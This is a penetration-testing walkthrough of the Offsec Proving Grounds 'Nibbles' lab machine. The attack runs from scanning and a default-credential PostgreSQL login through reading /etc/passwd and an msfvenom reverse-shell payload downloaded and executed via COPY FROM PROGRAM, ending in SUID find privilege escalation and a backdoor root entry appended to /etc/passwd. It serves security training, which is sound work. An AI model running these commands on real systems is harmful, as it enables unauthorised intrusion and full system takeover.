# NIBBLES — Offsec Proving Grounds Writeup

---

## 1. Recon

### Target Information

| Field | Value |
|-------|-------|
| **IP Address** | `N/A` |
| **Hostname** | `N/A` |
| **Operating System** | TBD — identified during enumeration |

---

## 2. Scanning

### Nmap — Port Discovery & Service Enumeration

> ⚠️ Full Nmap output not captured.

### Open Ports Summary

```
21/tcp   open   ftp          syn-ack ttl 61 vsftpd 3.0.3
22/tcp   open   ssh          syn-ack ttl 61 OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp   open   http         syn-ack ttl 61 Apache httpd 2.4.38 ((Debian))
139/tcp  closed netbios-ssn  reset ttl 61
445/tcp  closed microsoft-ds reset ttl 61
5437/tcp open   postgresql   syn-ack ttl 61 PostgreSQL DB 11.3 - 11.9
```

---

## 3. Enumeration

```bash
# 21/tcp   open   ftp          syn-ack ttl 61 vsftpd 3.0.3
-----------------------------------------------------------
- checking anonymous login 
sudo ftp ftp://anonymous:anonymous@$ip
	- Login Failed

- Bruteforce default credentials
sudo hydra -v -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt -f ftp://$ip
	- 0 valid password found
- No Progress

# 80/tcp   open   http         syn-ack ttl 61 Apache httpd 2.4.38 ((Debian))
------------------------------------------------------------------------------
- Fuzzing 
sudo ffuf -c  -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -of md -o fuzz/ffuf-raft-large-files -fc 403,404 -u $url/FUZZ
index.html              [Status: 200, Size: 1272, Words: 178, Lines: 30, Duration: 37ms]
page2.html              [Status: 200, Size: 4115, Words: 617, Lines: 170, Duration: 36ms]
- No Progress

# 5437/tcp open   postgresql   syn-ack ttl 61 PostgreSQL DB 11.3 - 11.9
------------------------------------------------------------------------
# Reference - https://book.hacktricks.xyz/network-services-pentesting/pentesting-postgresql
- Login using default postgresql credentials - postgres:postgres
sudo psql -h $ip -p 5437 -U postgres
Password: postgres
psql (17.0 (Debian 17.0-1+b2), server 11.7 (Debian 11.7-0+deb10u1))
SSL connection (protocol: TLSv1.3, cipher: TLS_AES_256_GCM_SHA384, compression: off, ALPN: none)
postgres# 


# 22/tcp   open   ssh          syn-ack ttl 61 OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
--------------------------------------------------------------------------------------------
```

---

## 4. Exploitation — Initial Foothold

```bash
# Reference - https://book.hacktricks.xyz/network-services-pentesting/pentesting-postgresql

# List database
postgres# \list

# Read file /etc/passwd
CREATE TABLE demo(t text);
COPY demo from '/etc/passwd';
SELECT * FROM demo;

# Found users
root:x:0:0:root:/root:/bin/bash                                                                                                                          
wilson:x:1000:1000:wilson,,,:/home/wilson:/bin/bash
postgres:x:106:113:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash

# Check Permission of postgres
postgres# \du
Role name |                         Attributes                          
-----------+------------------------------------------------------------
 postgres  | Superuser, Create role, Create DB, Replication, Bypass RLS    

# Superuser - able to execute commands
# Reverse shell - host on Port 80 and download
sudo msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.45.203 LPORT=80 -f elf -o shell.elf

sudo python3 -m http.server 80
192.168.179.47 - - [14/Nov/2024 22:29:22] "GET /shell.elf HTTP/1.1" 200 -
^C

# RCE
postgres=# CREATE TABLE cmd_exec(cmd_output text);
CREATE TABLE
postgres=# COPY cmd_exec FROM PROGRAM 'wget 192.168.45.203/shell.elf';
COPY 0
postgres=# SELECT * FROM cmd_exec;
 cmd_output 
------------
(0 rows)

postgres=# DROP TABLE IF EXISTS cmd_exec;
DROP TABLE
postgres=# CREATE TABLE cmd_exec(cmd_output text);
CREATE TABLE
postgres=# COPY cmd_exec FROM PROGRAM 'chmod +x ./shell.elf';
COPY 0
postgres=# SELECT * FROM cmd_exec;
 cmd_output 
------------
(0 rows)

# Listener on port 80
sudo nc -nvlp 80

postgres=# DROP TABLE IF EXISTS cmd_exec;
DROP TABLE
postgres=# CREATE TABLE cmd_exec(cmd_output text);
CREATE TABLE
postgres=# COPY cmd_exec FROM PROGRAM './shell.elf';

# postgres shell
id
uid=106(postgres) gid=113(postgres) groups=113(postgres),112(ssl-cert)                        
```

---

## 5. Privilege Escalation

```bash
# Reference
https://gtfobins.github.io/gtfobins/find/#suid

# SUID
find / -perm -u=s -type f 2>/dev/null
- Found
/usr/bin/find

# Privesc
/usr/bin/find . -exec /bin/sh -p \; -quit
id
uid=106(postgres) gid=113(postgres) euid=0(root) groups=113(postgres),112(ssl-cert)

# euid=0(root)

# Create an entry on /etc/passwd with creds newroot:password
newroot:B5Ihtdc111Eqk:0:0:root:/root:/bin/bash

# Proper root shell
echo "newroot:B5Ihtdc111Eqk:0:0:root:/root:/bin/bash" >> /etc/passwd

su newroot
Passoword: password
# root
```

---

## 6. Root / Administrator — Pwned! 🏴

```bash
uid=0(root) groups=113(postgres),112(ssl-cert)
```

---

*Writeup organized by: Recon → Scanning → Enumeration → Exploitation → Privilege Escalation → Root/Administrator*